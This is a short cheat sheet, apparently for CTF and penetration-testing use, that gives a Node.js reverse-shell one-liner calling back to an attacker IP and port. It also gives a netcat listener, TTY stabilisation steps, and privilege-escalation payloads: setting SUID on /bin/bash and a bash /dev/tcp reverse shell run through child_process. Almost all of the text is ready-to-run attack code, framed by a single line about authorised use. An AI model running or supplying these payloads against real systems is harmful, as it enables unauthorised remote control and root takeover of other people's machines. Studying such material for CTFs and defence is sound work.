# Node.js Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

For boxes running an Express app or any service where you can reach a `node` binary or inject JavaScript.

## Usage
Fill in your IP and port, then run the one-liner on the target. Swap `/bin/sh` for `cmd.exe` on Windows.

```javascript
node -e 'const c=require("child_process"),n=require("net"),s=new n.Socket();s.connect(PORT,"IP",()=>{const sh=c.spawn("/bin/sh",[]);s.pipe(sh.stdin);sh.stdout.pipe(s);sh.stderr.pipe(s);});'
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

## Stabilization
On a Linux target, turn the raw shell into an interactive TTY. Run these in order.

1. Spawn a pty on the target. If Python is missing, fall back to `script -qc /bin/bash /dev/null`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.

## Injection variant (privilege escalation)

When a `.js` file runs under node as root, or an `eval` or template takes your input, use one of these. Swap `/bin/bash` for `cmd.exe` on Windows.

Inside a script run as root:

```javascript
require('child_process').execSync('chmod +s /bin/bash')
```

Local interactive shell when a terminal is attached:

```javascript
require('child_process').spawn('/bin/bash',{stdio:'inherit'})
```

Reverse shell:

```javascript
require('child_process').exec('bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"')
```
